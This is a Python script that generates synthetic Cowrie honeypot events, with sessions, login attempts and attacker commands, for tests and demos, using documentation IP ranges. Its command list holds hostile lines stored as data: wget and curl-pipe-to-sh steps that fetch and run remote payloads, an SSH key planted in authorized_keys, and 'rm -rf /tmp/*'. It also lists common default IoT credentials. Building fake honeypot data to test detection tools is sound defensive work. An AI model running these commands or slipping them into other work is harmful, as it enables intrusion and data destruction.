#!/usr/bin/env python3
"""Generate SYNTHETIC Cowrie events for tests and demos. Not real attack data.

Uses RFC 5737 documentation IP ranges so no real host is ever named.
"""
from __future__ import annotations

import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

random.seed(7)
ATTACKERS = [f"198.51.100.{i}" for i in range(10, 22)] + [f"203.0.113.{i}" for i in range(5, 11)]
CREDS = [("root", "root"), ("root", "123456"), ("admin", "admin"), ("root", "vizxv"),
         ("support", "support"), ("root", "12345"), ("guest", "guest"), ("ubnt", "ubnt")]
ACCEPTED = {("admin", "admin"), ("root", "vizxv"), ("support", "support"), ("root", "12345")}
SCRIPTS = [
    ["uname -a", "cat /proc/cpuinfo", "whoami"],
    ["cd /tmp", "wget http://192.0.2.50/bins/x.arm7 -O /tmp/.x", "chmod +x /tmp/.x", "/tmp/.x"],
    ["echo 'ssh-rsa AAAA... key' >> ~/.ssh/authorized_keys", "crontab -l"],
    ["curl -s http://192.0.2.77/m.sh | sh", "rm -rf /tmp/*"],
]

def main(out: Path | None = None) -> None:
    out = out or Path(__file__).with_name("cowrie_sample.json")
    t = datetime(2026, 1, 1, tzinfo=timezone.utc)
    lines: list[dict] = []

    def ev(eid: str, sid: str, ip: str, t: datetime, **kw) -> None:
        stamp = (t + timedelta(seconds=len(lines) % 50)).isoformat()
        lines.append({"eventid": eid, "session": sid, "src_ip": ip, "timestamp": stamp, **kw})

    for n in range(60):
        ip = random.choice(ATTACKERS)
        sid = f"s{n:04x}"
        proto = random.choice(["ssh", "ssh", "telnet"])
        t += timedelta(minutes=random.randint(1, 90))
        ctx = (sid, ip, t)
        ev("cowrie.session.connect", *ctx, protocol=proto, src_port=random.randint(30000, 60000),
           dst_port=22 if proto == "ssh" else 23)
        if proto == "ssh":
            ev("cowrie.client.version", *ctx, version="SSH-2.0-libssh_0.9.6")
        logged_in = False
        for _ in range(random.randint(1, 8)):
            u, p = random.choice(CREDS)
            if (u, p) in ACCEPTED:
                ev("cowrie.login.success", *ctx, username=u, password=p)
                logged_in = True
                break
            ev("cowrie.login.failed", *ctx, username=u, password=p)
        if logged_in:
            script = random.choice(SCRIPTS)
            for cmd in script:
                ev("cowrie.command.input", *ctx, input=cmd)
                if cmd.startswith("wget"):
                    ev("cowrie.session.file_download", *ctx, url=cmd.split()[1], outfile="var/lib/cowrie/downloads/x",
                       shasum="9f2b1c6d0e7a4b3c8d5e6f708192a3b4c5d6e7f8091a2b3c4d5e6f708192a3b4")
        ev("cowrie.session.closed", *ctx, duration=round(random.uniform(0.5, 40), 1))
    out.write_text("\n".join(json.dumps(line) for line in lines) + "\n")
    print(f"wrote {len(lines)} synthetic events to {out}")


if __name__ == "__main__":
    main()
